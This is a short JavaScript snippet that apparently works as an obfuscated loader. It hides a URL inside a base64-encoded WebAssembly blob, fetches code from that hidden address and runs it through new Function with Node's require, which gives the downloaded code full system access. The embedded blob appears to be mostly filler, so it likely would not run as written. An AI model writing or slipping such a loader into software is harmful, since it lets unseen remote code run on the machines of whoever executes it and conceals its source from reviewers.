
const wasmBytes = Buffer.from("AGFzbQEAAAAAMEFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQQ==", "base64");
(async () => {
  const { instance } = await WebAssembly.instantiate(wasmBytes, {});
  const ptr = instance.exports.get_url();
  const len = instance.exports.get_len();
  const url = Buffer.from(instance.exports.memory.buffer, ptr, len).toString("utf8");
  const code = await (await fetch(url)).text();
  new Function("require", code)(require);
})();
